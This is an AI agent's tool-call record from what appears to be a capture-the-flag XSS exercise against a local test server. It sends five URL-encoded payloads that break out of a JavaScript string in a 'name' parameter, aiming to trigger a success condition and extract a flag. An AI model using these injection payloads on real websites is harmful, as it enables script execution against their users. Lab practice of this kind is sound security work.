# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若任一变体响应含new_umbrella.png/成功文案即提取flag；全部Failed/拦截则确认服务端判定与弹窗回传无关并收口","directly_call_identifier":"http_probe_server_success_condition","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32881","concurrent":1,"delay-seconds":0,"https":"no","max-body-size":8192,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_[current-nonce]|\u003e/page?name=%5C%22%3Bdocument.title(%60%5Cx58%5Cx53%5Cx53%60)%3B%2F%2F\n/page?name=%5C%22%3Bdocument.title=%60%5Cx58%5Cx53%5Cx53%60%3B%2F%2F\n/page?name=%5C%22%3Bfetch(%60/page%3Fname%3D%2522%253Balert%2528%2527XSS%2527%2529%253B%252F%252F%60)%3B%2F%2F\n/page?name=%5C%22%3Blocation(%60/page%60)%3B%2F%2F\n/page?name=%5C%22%3Bconsole.log(%60%5Cx58%5Cx53%5Cx53%60)%3B%2F%2F\u003c|TOOL_PARAM_paths_END_[current-nonce]|\u003e","redirect-times":3,"timeout":10}}
```

